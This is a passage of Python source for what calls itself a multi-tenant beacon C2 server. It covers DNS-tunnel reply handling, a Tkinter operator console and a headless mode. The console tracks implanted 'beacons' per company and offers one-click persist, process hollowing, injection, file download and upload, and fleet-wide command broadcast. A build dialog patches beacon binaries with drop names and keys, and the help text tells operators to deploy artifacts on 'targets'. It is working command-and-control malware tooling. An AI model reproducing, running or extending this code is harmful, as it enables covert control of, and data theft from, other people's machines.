                if time.time() - a.dns_buf_at > 90:
                    a.dns_buf.clear()          # stale partial, start over
                if a.dns_buf[:1] != bytes([VER]):
                    a.dns_buf.clear()
                a.dns_buf.extend(chunk)
                a.dns_buf_at = time.time()
                if len(a.dns_buf) > MAX_BODY * 2:
                    a.dns_buf.clear()
                try:
                    _, rkind, rdata = unseal(bytes(tenant["psk"]), aid, bytes(a.dns_buf))
                except ValueError:
                    pass
                else:
                    a.dns_buf.clear()
                    out = self.process(tenant["id"], aid, rkind, rdata, ip, "dns",
                                       bool(self.cfg.get("turbo")))
                    a.dns_pending = ""
                    if out:
                        a.dns_pending = seal(bytes(tenant["psk"]), aid, self._bump(a),
                                             out[0], out[1]).hex()
                        a.dns_cursor = 0

        payload = ""
        if a.dns_pending and a.dns_cursor < len(a.dns_pending):
            payload = a.dns_pending[a.dns_cursor:a.dns_cursor + DNS_SLICE]
            a.dns_cursor += DNS_SLICE
        rdata = b""
        for i in range(0, len(payload), 255):
            chunk = payload[i:i + 255].encode()
            rdata += bytes([len(chunk)]) + chunk
        hdr = qid + b"\x81\x80" + struct.pack(">HHHH", 1, 1 if payload else 0, 0, 0)
        if not payload:                    # [FIX 7] no record when the answer is empty
            return hdr + question
        return hdr + question + b"\xc0\x0c" + struct.pack(">HHIH", 16, 1, 0,
                                                         len(rdata)) + rdata


# ══════════════════════════════════════════════════════════ 6. gui ══

class Workspace:
    def __init__(self, app, tid: str):
        import tkinter as tk
        from tkinter import ttk

        self.tk, self.ttk = tk, ttk
        self.app, self.core, self.tid = app, app.core, tid
        self.frame = ttk.Frame(app.root)
        self.logs: dict[str, list] = {}
        self.dl: dict[str, dict] = {}
        self.cur = None
        self.hist: list[str] = []
        self.hpos = 0
        self._build()

    def _build(self):
        tk, ttk = self.tk, self.ttk
        cols = ("id", "user", "host", "adm", "os", "ip", "seen")
        self.tree = ttk.Treeview(self.frame, columns=cols, show="headings", height=30)
        for c, w in zip(cols, (96, 62, 74, 34, 46, 96, 52)):
            self.tree.heading(c, text=c)
            self.tree.column(c, width=w, anchor="w")
        self.tree.tag_configure("adm", foreground="#e0b070")
        self.tree.pack(side="left", fill="y")
        self.tree.bind("<<TreeviewSelect>>", self._select)

        side = ttk.Frame(self.frame)
        side.pack(side="left", fill="both", expand=True)
        self.out = tk.Text(side, bg="#0b0d0f", fg="#cfcfcf", font=("Consolas", 10),
                           wrap="word", relief="flat", state="disabled")
        self.out.pack(fill="both", expand=True)
        for tag, fg in (("cmd", "#6fa8dc"), ("err", "#e06c6c"),
                        ("out", "#cfcfcf"), ("sys", "#7d8b99")):
            self.out.tag_configure(tag, foreground=fg)

        row = ttk.Frame(side)
        row.pack(fill="x", pady=4)
        self.entry = tk.Entry(row, bg="#16191c", fg="#e6e6e6", relief="flat",
                              insertbackground="#e6e6e6", font=("Consolas", 10))
        self.entry.pack(side="left", fill="x", expand=True, padx=4, ipady=5)
        self.entry.bind("<Return>", self.send)
        self.entry.bind("<Up>", lambda _e: self._hist(-1))
        self.entry.bind("<Down>", lambda _e: self._hist(1))
        tk.Button(row, text="Send", command=self.send, bg="#1d2126", fg="#d6d6d6",
                  relief="flat", width=7).pack(side="left")
        tk.Button(row, text="All", command=self.broadcast, bg="#1d2126",
                  fg="#d6d6d6", relief="flat", width=5).pack(side="left", padx=3)

        tools = ttk.Frame(side)
        tools.pack(fill="x", pady=(0, 4))
        buttons = [
            ("sysinfo", lambda: self._quick("sysinfo")),
            ("ls", lambda: self._quick("ls")),
            ("ps", lambda: self._quick("ps")),
            ("pwd", lambda: self._quick("pwd")),
            ("persist", lambda: self._quick("persist")),
            ("regen", lambda: self._quick("regen")),
            ("hollow", lambda: self._quick("hollow")),
            ("inject", lambda: self._quick("inject ")),
            ("sleep", lambda: self._quick("sleep 60")),
            ("dl", self.dl_dialog),
            ("ul", self.ul_dialog),
            ("uninst", lambda: self._quick("uninstall")),
        ]
        for txt, fn in buttons:
            tk.Button(tools, text=txt, bg="#16191c", fg="#9fb0c0", relief="flat",
                      font=("Consolas", 8), command=fn).pack(side="left", padx=2)

    def _select(self, _e=None):
        sel = self.tree.selection()
        if not sel:
            return
        self.cur = sel[0]
        self.out.config(state="normal")
        self.out.delete("1.0", "end")
        for _ok, text, tag in self.logs.get(self.cur, []):
            self.out.insert("end", text, tag)
        self.out.see("end")
        self.out.config(state="disabled")

    def feed(self, key: str, ok: bool, text: str):
        tag = "out" if ok else "err"
        self.logs.setdefault(key, []).append((ok, text, tag))
        del self.logs[key][:-4000]
        if key == self.cur:
            self.out.config(state="normal")
            self.out.insert("end", text, tag)
            self.out.see("end")
            self.out.config(state="disabled")

    def upsert(self, a: Agent):
        vals = (a.id, a.user, a.host, "Y" if a.admin else "", a.os, a.ip,
                time.strftime("%H:%M:%S", time.localtime(a.last)))
        tags = ("adm",) if a.admin else ()
        if self.tree.exists(a.key):
            self.tree.item(a.key, values=vals, tags=tags)
        else:
            self.tree.insert("", "end", iid=a.key, values=vals, tags=tags)
            if self.cur is None:
                self.tree.selection_set(a.key)

    def send(self, _e=None):
        line = self.entry.get().strip()
        if not line or not self.cur:
            return
        if not self.core.store.can_write(self.app.op):
            return self.app.sys("viewer: read-only")
        self.hist.append(line)
        self.hpos = len(self.hist)
        self.entry.delete(0, "end")
        if not self.core.send(self.tid, self.cur.split("/", 1)[1], line,
                              self.app.op["id"]):
            self.app.sys(f"{self.cur}: busy or queue full")

    def broadcast(self):
        line = self.entry.get().strip()
        targets = list(self.tree.selection()) or list(self.tree.get_children())
        if not line or not targets:
            return
        from tkinter import messagebox
        if not messagebox.askyesno("broadcast", f"run on {len(targets)} beacon(s)?\n\n{line}"):
            return
        for key in targets:
            self.core.send(self.tid, key.split("/", 1)[1], line, self.app.op["id"])
        self.entry.delete(0, "end")

    def _quick(self, c):
        self.entry.delete(0, "end")
        self.entry.insert(0, c)
        self.send()

    def _hist(self, d):
        if not self.hist:
            return
        self.hpos = max(0, min(len(self.hist), self.hpos + d))
        self.entry.delete(0, "end")
        if self.hpos < len(self.hist):
            self.entry.insert(0, self.hist[self.hpos])

    # transfers
    def dl_dialog(self):
        from tkinter import filedialog, simpledialog
        if not self.cur:
            return
        remote = simpledialog.askstring("download", "remote path:", parent=self.app.root)
        if not remote:
            return
        local = filedialog.asksaveasfilename(parent=self.app.root)
        if not local:
            return
        a = self.core.agents[self.cur]
        if not self.core.send(self.tid, self.cur.split("/", 1)[1],
                              f"download {remote} 0 {DL_CHUNK}", self.app.op["id"]):
            self.app.sys(f"{self.cur}: busy or queue full")
            return
        a.busy = "down"
        self.dl[self.cur] = {"remote": remote, "local": local, "fh": open(local, "wb")}

    def ul_dialog(self):
        from tkinter import filedialog, simpledialog
        if not self.cur:
            return
        local = filedialog.askopenfilename(parent=self.app.root)
        if not local:
            return
        remote = simpledialog.askstring("upload", "remote path:", parent=self.app.root)
        if not remote:
            return
        threading.Thread(target=self._upload,
                         args=(self.cur, local, remote), daemon=True).start()

    def _upload(self, key, local, remote):
        a = self.core.agents[key]
        a.busy = "q"
        data = Path(local).read_bytes()
        step = 32 * 1024
        for off in range(0, max(len(data), 1), step):
            self.core.send(self.tid, key.split("/", 1)[1],
                           f"upload {remote} {off} {data[off:off + step].hex()}",
                           self.app.op["id"])
            time.sleep(0.15)
        a.busy = ""
        self.app.q.put(("out", key, True, f"upload done ({len(data)} bytes)\n", "sys"))

    def chunk(self, key: str, text: str):
        d = self.dl.get(key)
        if not d:
            return
        head, _, body = text.partition("\n")
        try:
            off, total = (int(x) for x in head.split("/"))
            raw = bytes.fromhex(body.strip())
        except ValueError:
            d["fh"].close()
            del self.dl[key]
            self.core.agents[key].busy = ""
            self.feed(key, False, "chunk decode failed\n")
            return
        d["fh"].write(raw)
        nxt = off + len(raw)
        if nxt < total:
            if self.core.send(self.tid, key.split("/", 1)[1],
                              f"download {d['remote']} {nxt} {DL_CHUNK}",
                              self.app.op["id"]):
                return
            d["fh"].close()
            self.core.agents[key].busy = ""
            del self.dl[key]
            self.feed(key, False, f"download stalled at {nxt}/{total}\n")
            return
        d["fh"].close()
        self.core.agents[key].busy = ""
        del self.dl[key]
        self.feed(key, True, f"downloaded {d['local']} ({total} bytes)\n")


class App:
    def __init__(self, store: Store, core: Core):
        import tkinter as tk
        from tkinter import ttk

        self.tk, self.ttk = tk, ttk
        self.store, self.core, self.q = store, core, core.ui
        self.ws: dict[str, Workspace] = {}
        self.tabs: dict[str, object] = {}
        self.op = None
        self._login()

    def _login(self):
        tk = self.tk
        self.login = tk.Tk()
        self.login.title("beacon // login")
        self.login.geometry("380x230")
        self.login.configure(bg="#101214")
        box = tk.Frame(self.login, bg="#101214")
        box.pack(expand=True, fill="both", padx=24, pady=18)
        tk.Label(box, text="operator console", bg="#101214", fg="#8fb3d9",
                 font=("Consolas", 13)).pack(anchor="w")
        self.l_user = self._field(box, "user")
        self.l_pass = self._field(box, "password", show="*")
        self.l_msg = tk.Label(box, text="", bg="#101214", fg="#e06c6c",
                              font=("Consolas", 9))
        self.l_msg.pack(anchor="w")
        tk.Button(box, text="Sign in", command=self._do_login, bg="#1d2126",
                  fg="#d6d6d6", relief="flat").pack(fill="x", pady=4)
        self.login.bind("<Return>", lambda _e: self._do_login())
        self.login.mainloop()

    def _field(self, parent, label, show=None):
        tk = self.tk
        tk.Label(parent, text=label, bg="#101214", fg="#7d8b99",
                 font=("Consolas", 9)).pack(anchor="w", pady=(6, 0))
        e = tk.Entry(parent, bg="#16191c", fg="#e6e6e6", relief="flat",
                     show=show or "", insertbackground="#e6e6e6",
                     font=("Consolas", 10))
        e.pack(fill="x", ipady=4)
        return e

    def _do_login(self):
        name, pw = self.l_user.get().strip(), self.l_pass.get()
        if self.store.ops_empty():
            if len(pw) < 8:
                self.l_msg.config(text="admin password needs 8+ chars")
                return
            self.store.add_op(name or "admin", pw, "admin", [])
        tok = self.store.login(name, pw)
        if not tok:
            self.l_msg.config(text="bad credentials")
            return
        self.op = self.store.session(tok)
        self.login.destroy()
        self._main()

    def _main(self):
        tk, ttk = self.tk, self.ttk
        self.root = tk.Tk()
        self.root.title(f"beacon // {self.op['name']} [{self.op['role']}]")
        self.root.geometry("1240x760")
        self.root.configure(bg="#101214")
        self.root.protocol("WM_DELETE_WINDOW", self._close)

        st = ttk.Style(self.root)
        st.theme_use("clam")
        st.configure("Treeview", background="#16191c", fieldbackground="#16191c",
                     foreground="#d6d6d6", rowheight=22, borderwidth=0)
        st.configure("Treeview.Heading", background="#1d2126", foreground="#8fb3d9")
        st.configure("TFrame", background="#101214")
        st.configure("TNotebook", background="#101214", borderwidth=0)

        bar = tk.Frame(self.root, bg="#0b0d0f", height=34)
        bar.pack(fill="x")
        self.status = tk.Label(bar, text="stopped", bg="#0b0d0f", fg="#c98b6b",
                               font=("Consolas", 9))
        self.status.pack(side="left", padx=8)
        for txt, fn in (("Stop", self._stop), ("Start", self._start),
                        ("Audit", self._audit_win), ("Help", self._help)):
            tk.Button(bar, text=txt, command=fn, bg="#1d2126", fg="#d6d6d6",
                      relief="flat", font=("Consolas", 9)).pack(side="right", padx=3)
        if self.op["role"] == "admin":
            for txt, fn in (("Companies", self._tenant_win),
                            ("Operators", self._op_win)):
                tk.Button(bar, text=txt, command=fn, bg="#1d2126", fg="#d6d6d6",
                          relief="flat", font=("Consolas", 9)).pack(side="right", padx=3)

        self.nb = ttk.Notebook(self.root)
        self.nb.pack(fill="both", expand=True)
        self._overview()
        self._open_tabs()

        self.log = tk.Text(self.root, height=5, bg="#0b0d0f", fg="#6f7d8a",
                           font=("Consolas", 8), relief="flat", state="disabled")
        self.log.pack(fill="x")
        self.root.after(100, self._pump)
        self.root.mainloop()

    def _overview(self):
        self.ov = self.ttk.Frame(self.root)
        cols = ("co", "id", "user", "host", "adm", "os", "ip", "seen")
        self.ov_tree = self.ttk.Treeview(self.ov, columns=cols, show="headings")
        for c, w in zip(cols, (90, 96, 62, 74, 34, 46, 96, 52)):
            self.ov_tree.heading(c, text=c)
            self.ov_tree.column(c, width=w, anchor="w")
        self.ov_tree.tag_configure("adm", foreground="#e0b070")
        self.ov_tree.pack(fill="both", expand=True)
        self.ov_tree.bind("<<TreeviewSelect>>", self._nav)
        self.nb.add(self.ov, text=" ALL ")

    def _frame_for(self, row):
        ws = self.ws.get(row["id"])
        if ws is None:
            ws = Workspace(self, row["id"])
            self.ws[row["id"]] = ws
        return ws

    def _open_tabs(self):
        for i, row in enumerate(self.store.tenants()):
            if not self.store.allowed(self.op, row["id"]) or row["id"] in self.tabs:
                continue
            ws = self._frame_for(row)
            self.nb.add(ws.frame, text=f" ● {row['name']} ")
            self.tabs[row["id"]] = ws.frame
            self.nb.tab(ws.frame, foreground=PALETTE[i % len(PALETTE)])

    def _nav(self, _e=None):
        sel = self.ov_tree.selection()
        if not sel:
            return
        ws = self.ws.get(sel[0].split("/", 1)[0])
        if ws is None:
            return
        self.nb.select(ws.frame)
        if ws.tree.exists(sel[0]):
            ws.tree.selection_set(sel[0])
            ws.tree.see(sel[0])

    def sys(self, text: str):
        """write a system line into the workspace of the selected tab"""
        frame = self.root.nametowidget(self.nb.select())
        for ws in self.ws.values():
            if ws.frame is frame:
                ws.feed(ws.cur or "", True, text + "\n")
                return

    def _help(self):
        from tkinter import messagebox
        messagebox.showinfo("help", HELP)

    def _start(self):
        try:
            self.core.start(self.core.cfg["host"], self.core.cfg["https_port"],
                            self.core.cfg["dns_port"])
        except OSError as exc:
            self.sys(f"bind failed: {exc}")

    def _stop(self):
        self.core.stop()

    def _close(self):
        self.core.stop()
        self.root.destroy()

    def _pump(self):
        try:
            while True:
                self._handle(self.q.get_nowait())
        except queue.Empty:
            pass
        self.root.after(100, self._pump)

    def _handle(self, ev):
        kind = ev[0]
        if kind in ("out", "chunk", "new", "upd"):
            key = ev[1]
            ws = self.ws.get(key.split("/", 1)[0])
            a = self.core.agents.get(key)
            if kind == "out" and ws:
                ws.feed(key, ev[2], ev[3])
            elif kind == "chunk" and ws:
                ws.chunk(key, ev[2])
            elif a:
                if ws:
                    ws.upsert(a)
                self._ov_upsert(a)
            return
        if kind == "log":
            self.log.config(state="normal")
            self.log.insert("end", f"{time.strftime('%H:%M:%S')} {ev[1]}\n")
            self.log.see("end")
            self.log.config(state="disabled")
        elif kind == "status":
            self.status.config(text=ev[1],
                               fg="#7ec27e" if ev[1] == "listening" else "#c98b6b")

    def _ov_upsert(self, a: Agent):
        if not a.tenant:
            return
        t = self.store.tenant(a.tenant)
        vals = (t["name"] if t else a.tenant, a.id, a.user, a.host,
                "Y" if a.admin else "", a.os, a.ip,
                time.strftime("%H:%M:%S", time.localtime(a.last)))
        if self.ov_tree.exists(a.key):
            self.ov_tree.item(a.key, values=vals, tags=("adm",) if a.admin else ())
        else:
            self.ov_tree.insert("", "end", iid=a.key, values=vals,
                                tags=("adm",) if a.admin else ())

    # company manager
    def _tenant_win(self):
        tk = self.tk
        w = tk.Toplevel(self.root)
        w.title("companies")
        w.geometry("700x440")
        w.configure(bg="#101214")
        cols = ("name", "zone", "on", "agents", "builds")
        tv = self.ttk.Treeview(w, columns=cols, show="headings")
        for c, wd in zip(cols, (170, 220, 40, 70, 70)):
            tv.heading(c, text=c)
            tv.column(c, width=wd, anchor="w")
        tv.pack(fill="both", expand=True, padx=8, pady=8)

        def refresh():
            tv.delete(*tv.get_children())
            for r in self.store.tenants(all_=True):
                n = len([a for a in self.core.agents.values() if a.tenant == r["id"]])
                tv.insert("", "end", iid=r["id"],
                          values=(r["name"], r["zone"],
                                  "Y" if r["enabled"] else "", n,
                                  len(self.store.artifacts(r["id"]))))

        def sel():
            s = tv.selection()
            return self.store.tenant(s[0]) if s else None

        def add():
            d = _TenantDialog(self, None)
            self.root.wait_window(d.win)
            refresh()

        def edit():
            row = sel()
            if row:
                d = _TenantDialog(self, row)
                self.root.wait_window(d.win)
                refresh()

        def toggle():
            row = sel()
            if row:
                self.store.update_tenant(row["id"], enabled=0 if row["enabled"] else 1)
                refresh()

        def build():
            row = sel()
            if row:
                d = _BuildDialog(self, row)
                self.root.wait_window(d.win)
                refresh()

        def artifacts():
            row = sel()
            if row:
                _ArtifactWindow(self, row)

        def delete():
            row = sel()
            if row and tk.messagebox.askyesno("delete", f"delete {row['name']}?"):
                self.store.delete_tenant(row["id"], self.op["id"])
                if row["id"] in self.tabs:
                    self.nb.forget(self.tabs.pop(row["id"]))
                refresh()

        bar = tk.Frame(w, bg="#101214")
        bar.pack(fill="x", padx=8, pady=(0, 8))
        for t, f in (("New", add), ("Edit", edit), ("Build", build),
                     ("Builds", artifacts), ("Enable/Disable", toggle),
                     ("Delete", delete)):
            tk.Button(bar, text=t, command=f, bg="#1d2126", fg="#d6d6d6",
                      relief="flat").pack(side="left", padx=2)
        refresh()

    def _op_win(self):
        tk = self.tk
        w = tk.Toplevel(self.root)
        w.title("operators")
        w.geometry("560x400")
        w.configure(bg="#101214")
        tv = self.ttk.Treeview(w, columns=("name", "role", "grants"), show="headings")
        for c, wd in (("name", 150), ("role", 90), ("grants", 280)):
            tv.heading(c, text=c)
            tv.column(c, width=wd, anchor="w")
        tv.pack(fill="both", expand=True, padx=8, pady=8)

        def refresh():
            tv.delete(*tv.get_children())
            for r in self.store.operators():
                g = self.store.db.execute(
                    "SELECT t.name FROM grants gr JOIN tenants t ON t.id=gr.tenant"
                    " WHERE gr.op=?", (r["id"],)).fetchall()
                tv.insert("", "end", iid=r["id"],
                          values=(r["name"], r["role"], ", ".join(x[0] for x in g)))

        def add():
            d = _OpDialog(self)
            self.root.wait_window(d.win)
            refresh()

        def delete():
            s = tv.selection()
            if s and s[0] != self.op["id"]:
                self.store.delete_op(s[0], self.op["id"])
                refresh()

        bar = tk.Frame(w, bg="#101214")
        bar.pack(fill="x", padx=8, pady=(0, 8))
        for t, f in (("New", add), ("Delete", delete)):
            tk.Button(bar, text=t, command=f, bg="#1d2126", fg="#d6d6d6",
                      relief="flat").pack(side="left", padx=2)
        refresh()

    def _audit_win(self):
        tk = self.tk
        w = tk.Toplevel(self.root)
        w.title("audit")
        w.geometry("820x440")
        w.configure(bg="#101214")
        txt = tk.Text(w, bg="#0b0d0f", fg="#9fb0c0", font=("Consolas", 9),
                      relief="flat", wrap="none")
        txt.pack(fill="both", expand=True, padx=8, pady=8)
        for r in self.store.audit_tail():
            t = time.strftime("%m-%d %H:%M:%S", time.localtime(r["ts"]))
            txt.insert("end", f"{t}  {r['name'] or '-':<12} {r['action']:<18} "
                              f"{r['tenant'] or '':<8} {r['detail']}\n")
        txt.config(state="disabled")


class _TenantDialog:
    def __init__(self, app: App, row):
        tk = app.tk
        self.app, self.row = app, row
        self.win = tk.Toplevel(app.root)
        self.win.title("company")
        self.win.geometry("420x400")
        self.win.configure(bg="#101214")
        self.v = {}
        for k, label, default in (
            ("name", "company name", row["name"] if row else ""),
            ("zone", "zone / SNI", row["zone"] if row else ""),
            ("transport", "transport (tls/dns/both)", row["transport"] if row else "tls"),
            ("max_body", "max body bytes", row["max_body"] if row else MAX_BODY),
            ("queue_cap", "queue cap", row["queue_cap"] if row else 64),
        ):
            tk.Label(self.win, text=label, bg="#101214", fg="#7d8b99",
                     font=("Consolas", 9)).pack(anchor="w", padx=12, pady=(6, 0))
            e = tk.Entry(self.win, bg="#16191c", fg="#e6e6e6", relief="flat",
                         font=("Consolas", 10))
            e.insert(0, str(default))
            e.pack(fill="x", padx=12, ipady=4)
            self.v[k] = e
        if row is None:
            tk.Label(self.win, text="psk", bg="#101214", fg="#7d8b99",
                     font=("Consolas", 9)).pack(anchor="w", padx=12, pady=(6, 0))
            self.psk = secrets.token_bytes(32)
            tk.Label(self.win, text=self.psk.hex(), bg="#16191c", fg="#8bd0c9",
                     font=("Consolas", 8), anchor="w").pack(fill="x", padx=12, ipady=4)
        tk.Button(self.win, text="Save", command=self.save, bg="#1d2126",
                  fg="#d6d6d6", relief="flat").pack(fill="x", padx=12, pady=10)

    def save(self):
        v = {k: e.get().strip() for k, e in self.v.items()}
        if not v["name"] or not v["zone"]:
            return
        try:
            mb, qc = int(v["max_body"]), int(v["queue_cap"])
        except ValueError:
            return
        if self.row is None:
            tid = self.app.store.add_tenant(v["name"], v["zone"], self.psk, mb, qc,
                                            v["transport"], self.app.op["id"])
            crt, key = issue(v["zone"], CERT_ROOT / tid)
            self.app.store.update_tenant(tid, crt=crt, key=key)
        else:
            self.app.store.update_tenant(
                self.row["id"], name=v["name"], zone=v["zone"],
                transport=v["transport"], max_body=mb, queue_cap=qc)
            if v["zone"] != self.row["zone"]:
                crt, key = issue(v["zone"], CERT_ROOT / f"{self.row['id']}-{int(time.time())}")
                self.app.store.update_tenant(self.row["id"], crt=crt, key=key)
            self.app.core.drop_ctx(self.row["id"])
        self.app._open_tabs()
        self.win.destroy()


class _OpDialog:
    def __init__(self, app: App):
        tk = app.tk
        self.app = app
        self.win = tk.Toplevel(app.root)
        self.win.title("operator")
        self.win.geometry("400x460")
        self.win.configure(bg="#101214")
        self.name = tk.Entry(self.win, bg="#16191c", fg="#e6e6e6", relief="flat")
        self.pw = tk.Entry(self.win, bg="#16191c", fg="#e6e6e6", relief="flat", show="*")
        for label, w in (("name", self.name), ("password", self.pw)):
            tk.Label(self.win, text=label, bg="#101214", fg="#7d8b99",
                     font=("Consolas", 9)).pack(anchor="w", padx=12, pady=(8, 0))
            w.pack(fill="x", padx=12, ipady=4)
        tk.Label(self.win, text="role", bg="#101214", fg="#7d8b99",
                 font=("Consolas", 9)).pack(anchor="w", padx=12, pady=(8, 0))
        self.role = tk.StringVar(value="operator")
        tk.OptionMenu(self.win, self.role, *ROLES).pack(anchor="w", padx=12)
        tk.Label(self.win, text="grants", bg="#101214", fg="#7d8b99",
                 font=("Consolas", 9)).pack(anchor="w", padx=12, pady=(8, 0))
        self.lb = tk.Listbox(self.win, selectmode="multiple", bg="#16191c",
                             fg="#d6d6d6", relief="flat", height=8,
                             exportselection=False)
        for t in app.store.tenants():
            self.lb.insert("end", t["name"])
        self.lb.pack(fill="x", padx=12)
        tk.Button(self.win, text="Create", command=self.save, bg="#1d2126",
                  fg="#d6d6d6", relief="flat").pack(fill="x", padx=12, pady=10)

    def save(self):
        name, pw = self.name.get().strip(), self.pw.get()
        if not name or len(pw) < 8:
            return
        tenants = self.app.store.tenants()
        grants = [tenants[i]["id"] for i in self.lb.curselection()]
        self.app.store.add_op(name, pw, self.role.get(), grants, self.app.op["id"])
        self.win.destroy()


class _BuildDialog:
    def __init__(self, app: App, tenant):
        tk = app.tk
        self.app, self.tenant = app, tenant
        self.win = tk.Toplevel(app.root)
        self.win.title(f"build // {tenant['name']}")
        self.win.geometry("460x520")
        self.win.configure(bg="#101214")
        avail = profiles()
        if not avail:
            tk.Label(self.win, text="no templates in ./templates", bg="#101214",
                     fg="#e06c6c", font=("Consolas", 10)).pack(pady=30)
            return

        tk.Label(self.win, text=f"zone  {tenant['zone']}", bg="#101214",
                 fg="#8bd0c9", font=("Consolas", 9)).pack(anchor="w", padx=12, pady=(10, 0))
        tk.Label(self.win, text=f"psk   {bytes(tenant['psk']).hex()[:24]}…",
                 bg="#101214", fg="#8bd0c9",
                 font=("Consolas", 9)).pack(anchor="w", padx=12)

        tk.Label(self.win, text="template", bg="#101214", fg="#7d8b99",
                 font=("Consolas", 9)).pack(anchor="w", padx=12, pady=(10, 0))
        self.tmpl = tk.StringVar(value=avail[0]["name"])
        tk.OptionMenu(self.win, self.tmpl, *[p["name"] for p in avail]).pack(
            anchor="w", padx=12)
        tk.Label(self.win, text="engine", bg="#101214", fg="#7d8b99",
                 font=("Consolas", 9)).pack(anchor="w", padx=12, pady=(10, 0))
        self.engine = tk.StringVar(value="patch")
        f = tk.Frame(self.win, bg="#101214")
        f.pack(anchor="w", padx=12)
        for opt, hint in (("patch", "fast, no toolchain"), ("cargo", "recompiles")):
            tk.Radiobutton(f, text=f"{opt} ({hint})", variable=self.engine,
                           value=opt, bg="#101214", fg="#d6d6d6",
                           selectcolor="#16191c", font=("Consolas", 8),
                           activebackground="#101214").pack(anchor="w")

        self.v = {}
        for k, label, default in (
            ("port", "port", 443),
            ("marker", "marker", "--bcn"),
            ("sleep", "sleep base (s)", 30),
            ("ua", "user agent", DEFAULT_UA),
            ("drop_names", "drop names (comma)", ", ".join(DEFAULT_DROPS)),
        ):
            tk.Label(self.win, text=label, bg="#101214", fg="#7d8b99",
                     font=("Consolas", 9)).pack(anchor="w", padx=12, pady=(8, 0))
            e = tk.Entry(self.win, bg="#16191c", fg="#e6e6e6", relief="flat",
                         font=("Consolas", 9))
            e.insert(0, str(default))
            e.pack(fill="x", padx=12, ipady=3)
            self.v[k] = e

        self.rotate = tk.BooleanVar(value=False)
        tk.Checkbutton(self.win, text="rotate PSK with this build", variable=self.rotate,
                       bg="#101214", fg="#d6d6d6", selectcolor="#16191c",
                       activebackground="#101214", font=("Consolas", 9)).pack(
                           anchor="w", padx=12, pady=8)
        self.msg = tk.Label(self.win, text="", bg="#101214", fg="#e06c6c",
                            font=("Consolas", 8), wraplength=430, justify="left")
        self.msg.pack(anchor="w", padx=12)
        tk.Button(self.win, text="Build", command=self.run, bg="#1d2126",
                  fg="#d6d6d6", relief="flat").pack(fill="x", padx=12, pady=8)

    def run(self):
        cfg = {
            "engine": self.engine.get(),
            "port": self.v["port"].get().strip(),
            "marker": self.v["marker"].get().strip(),
            "sleep": self.v["sleep"].get().strip(),
            "ua": self.v["ua"].get().strip(),
            "drop_names": [d.strip() for d in self.v["drop_names"].get().split(",") if d.strip()],
            "rotate": self.rotate.get(),
        }
        self.msg.config(text="building…", fg="#7d8b99")
        self.win.update_idletasks()

        def work():
            try:
                path = self.app.core.build(self.tenant["id"], self.tmpl.get(), cfg,
                                           self.app.op["id"])
            except (BuildError, OSError, ValueError) as exc:
                self.app.root.after(0, lambda: self.msg.config(text=str(exc)[:200]))
                return
            self.app.root.after(0, lambda: self.msg.config(
                text=f"ok  {path}", fg="#7ec27e"))

        threading.Thread(target=work, daemon=True).start()


class _ArtifactWindow:
    def __init__(self, app: App, tenant):
        tk = app.tk
        w = tk.Toplevel(app.root)
        w.title(f"builds // {tenant['name']}")
        w.geometry("720x360")
        w.configure(bg="#101214")
        tv = app.ttk.Treeview(w, columns=("when", "profile", "engine", "size", "sha"),
                              show="headings")
        for c, wd in zip(("when", "profile", "engine", "size", "sha"),
                         (130, 110, 70, 80, 260)):
            tv.heading(c, text=c)
            tv.column(c, width=wd, anchor="w")
        tv.pack(fill="both", expand=True, padx=8, pady=8)
        rows = {}
        for r in app.store.artifacts(tenant["id"]):
            rows[r["id"]] = r["path"]
            tv.insert("", "end", iid=r["id"], values=(
                time.strftime("%Y-%m-%d %H:%M", time.localtime(r["created"])),
                r["profile"], r["engine"], r["size"], r["sha256"][:32]))

        def save_as():
            from tkinter import filedialog
            s = tv.selection()
            if not s:
                return
            src = Path(rows[s[0]])
            dst = filedialog.asksaveasfilename(parent=w, initialfile=src.name)
            if dst:
                shutil.copy2(src, dst)

        tk.Button(w, text="Save as…", command=save_as, bg="#1d2126", fg="#d6d6d6",
                  relief="flat").pack(padx=8, pady=(0, 8), anchor="w")


HELP = """\
Each company is its own tab with its own fleet. ALL is read-only.

  Enter      send to the selected beacon
  All        broadcast to the selection, or the whole company if none
  dl / ul    download / upload a file
  Companies  create, edit, build, enable, delete
  Builds     past artifacts, save as
  Operators  accounts, roles, per-company grants
  Audit      command, auth and build trail

Artifacts land in ./artifacts/<company>/. Deploy one, then install
certs/<company>/ca.crt on that company's targets.
Routing is Host header, then SNI, then PSK trial.

Templates are registered once, from a binary already built with the
patch slots:  python bcn_server.py --init-template win-x64:path\\beacon.exe
"""


# ═════════════════════════════════════════════════════════ 7. headless ══

def headless(core: Core, store: Store) -> None:
    core.start(core.cfg["host"], core.cfg["https_port"], core.cfg["dns_port"])
    cur = None

    def printer():
        while True:
            ev = core.ui.get()
            if ev[0] == "out":
                print(f"[{ev[1]}] {ev[3].rstrip()}")
            elif ev[0] == "chunk":
                print(f"[{ev[1]}] {ev[2].splitlines()[0]}")
            elif ev[0] == "log":
                print(f"  . {ev[1]}")

    threading.Thread(target=printer, daemon=True).start()
    print("companies | agents <co> | use <co>/<beacon> | build <co> <tmpl> | <cmd>\n")
    while True:
        try:
            line = input().strip()
        except EOFError:
            return
        if not line:
            continue
        if line == "companies":
            for t in store.tenants():
                print(f"  {t['id']}  {t['name']}  {t['zone']}")
        elif line.startswith("agents "):
            tid = line.split(None, 1)[1]
            for a in core.agents.values():
                if a.tenant == tid:
                    print(f"  {a.key}  {a.user}@{a.host}")
        elif line.startswith("use "):
            cur = line.split(None, 1)[1]
        elif line.startswith("build "):
            _, tid, tmpl = line.split(None, 2)
            try:
                p = core.build(tid, tmpl, {"engine": "patch", "port": 443,
                                           "marker": "--bcn", "sleep": 30,
                                           "ua": DEFAULT_UA, "rotate": True},
                               "headless")
                print(f"  built {p}")
            except (BuildError, OSError) as exc:
                print(f"  {exc}")
        elif cur:
            tid, aid = cur.split("/", 1)
            core.send(tid, aid, line, "headless")


# ═══════════════════════════════════════════════════════════ main ══

def main() -> int:
    ap = argparse.ArgumentParser(description="multi-tenant beacon C2 server")
    ap.add_argument("--zone", default="c2.example.com")
    ap.add_argument("--host", default="0.0.0.0")
    ap.add_argument("--https-port", type=int, default=443)
    ap.add_argument("--dns-port", type=int, default=53)
    ap.add_argument("--turbo", action="store_true")
    ap.add_argument("--sample", help="recover PSK+zone from a beacon and print")
    ap.add_argument("--init-template", help="name:file[:arch] to register a template")
    ap.add_argument("--bootstrap", help="user:pass to create an admin")
    ap.add_argument("--headless", action="store_true")
    args = ap.parse_args()

    if args.init_template:
        return init_template(args.init_template)

    if args.sample:
